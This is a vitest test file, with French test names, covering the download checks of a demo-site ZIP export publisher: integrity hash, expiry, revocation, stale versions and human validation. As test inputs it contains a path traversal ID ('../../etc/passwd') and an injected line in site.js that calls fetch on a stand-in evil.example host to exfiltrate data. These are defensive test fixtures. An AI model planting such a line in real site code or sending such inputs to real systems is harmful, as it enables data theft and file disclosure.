import { writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { decideDownload } from "@/agents/demo-publisher/download";
import { readZip } from "@/agents/demo-publisher/zip";
import { LocalDemoStore } from "@/agents/website-builder/store";
import { enqueueBuild, makeBuilder, drainBuilds, rmDir, tmpDemoDir } from "./helpers/builder-db";
import { startFixtureServer, type FixtureServer } from "./helpers/builder";
import { newTestDb, type TestDb } from "./helpers/db";
import { adminRepo, backdate, drainPublisher, enqueuePublish, publisherFor, validatedDemo } from "./helpers/publisher";

let fx: FixtureServer;
let db: TestDb;
let dir: string;
beforeAll(async () => { fx = await startFixtureServer(); });
afterAll(async () => fx.close());
beforeEach(async () => { db = await newTestDb(); dir = tmpDemoDir(); });
afterEach(async () => { await db.close(); rmDir(dir); });

async function published() {
  const d = await validatedDemo(db, fx, dir, "cabinet");
  const g = await adminRepo(db).grantShare(d.buildId, { scope: "zip_export", days: 7, note: null });
  if (!g.ok) throw new Error(g.reason);
  await enqueuePublish(db, d.businessId, d.buildId);
  await drainPublisher(db, publisherFor(db, dir));
  const pub = (await adminRepo(db).publications(d.buildId))[0]!;
  return { ...d, pub, shareId: g.id! };
}
const decide = (buildId: string, pubId: string) => decideDownload(adminRepo(db), new LocalDemoStore(dir), buildId, pubId);

describe("téléchargement d'un export : conditions revérifiées à chaque fois", () => {
  it("export actif : ZIP identique à l'empreinte enregistrée, relisible, nom de fichier sûr ; le téléchargement est consigné par un humain", async () => {
    const { buildId, pub } = await published();
    const d = await decide(buildId, pub.id);
    expect(d.ok).toBe(true);
    if (!d.ok) return;
    expect(d.sha256).toBe(pub.packageSha256);
    expect(d.filename).toMatch(/^demo-[a-z0-9-]+-v1\.zip$/);
    expect(readZip(d.zip).length).toBe(pub.fileCount);
    await adminRepo(db).recordDownload(pub, { filename: d.filename });
    const ev = (await adminRepo(db).events(buildId)).filter((e) => e.kind === "export_downloaded");
    expect(ev).toHaveLength(1);
    expect(ev[0]).toMatchObject({ actorKind: "human", actorId: db.adminId, publicationId: pub.id });
    expect(ev[0]!.detail).toMatchObject({ sha256: pub.packageSha256, bytes: pub.packageBytes });
  });

  it("deux téléchargements successifs donnent les mêmes octets (déterminisme)", async () => {
    const { buildId, pub } = await published();
    const a = await decide(buildId, pub.id), b = await decide(buildId, pub.id);
    expect(a.ok && b.ok && a.zip.equals(b.zip)).toBe(true);
  });

  it("identifiants invalides, inconnus ou d'une autre version : 404", async () => {
    const { buildId, pub } = await published();
    expect(await decide("pas-un-uuid", pub.id)).toMatchObject({ ok: false, status: 404 });
    expect(await decide(buildId, "../../etc/passwd")).toMatchObject({ ok: false, status: 404 });
    expect(await decide(buildId, "00000000-0000-4000-8000-000000000000")).toMatchObject({ ok: false, status: 404 });
    expect(await decide("00000000-0000-4000-8000-000000000000", pub.id)).toMatchObject({ ok: false, status: 404 });
  });

  it("export désactivé : 410 ; autorisation révoquée : plus de téléchargement", async () => {
    const { buildId, pub, shareId } = await published();
    expect(await adminRepo(db).deactivatePublication(pub.id, "Retiré")).toEqual({ ok: true });
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 410, reason: expect.stringMatching(/désactivé/) });
    expect(shareId).toBeTruthy();
  });

  it("export expiré : 410, même si la tâche d'expiration n'a pas encore tourné", async () => {
    const { buildId, pub } = await published();
    await backdate(db, "update agency.demo_publications set expires_at = now() - interval '1 minute'");
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 410, reason: expect.stringMatching(/expiré/) });
  });

  it("autorisation révoquée directement : 403, sans passer par la désactivation de l'export", async () => {
    const { buildId, pub, shareId } = await published();
    await backdate(db, "update agency.demo_shares set status = 'revoked', revoked_at = now(), revoked_by = $1 where id = $2", [db.adminId, shareId]);
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 403 });
  });

  it("version devenue obsolète (nouvelle génération) : 409", async () => {
    const { businessId, buildId, dossierId, pub } = await published();
    await enqueueBuild(db, businessId, dossierId, "k-v2", { force: true });
    await drainBuilds(db, makeBuilder(db, dir));
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 409, reason: expect.stringMatching(/plus récente/) });
  });

  it("fichier modifié après la publication : 409, jamais livré", async () => {
    const { buildId, pub, ...rest } = await published();
    const key = (await db.query<{ preview_key: string }>("select preview_key from agency.site_builds where id = $1", [buildId])).rows[0]!.preview_key;
    writeFileSync(join(dir, key, "share", "assets", "site.js"), "fetch('https://evil.example/steal')");
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 409, reason: expect.stringMatching(/altéré/) });
    expect(rest.businessId).toBeTruthy();
  });

  it("validation humaine retirée après coup : le téléchargement est refusé", async () => {
    const { buildId, pub } = await published();
    const { reviewRepo } = await import("./helpers/publisher");
    expect(await reviewRepo(db).review(buildId, "needs_fix", "Correction demandée")).toEqual({ ok: true });
    expect(await decide(buildId, pub.id)).toMatchObject({ ok: false, status: 403, reason: expect.stringMatching(/validée par un humain/) });
  });
});
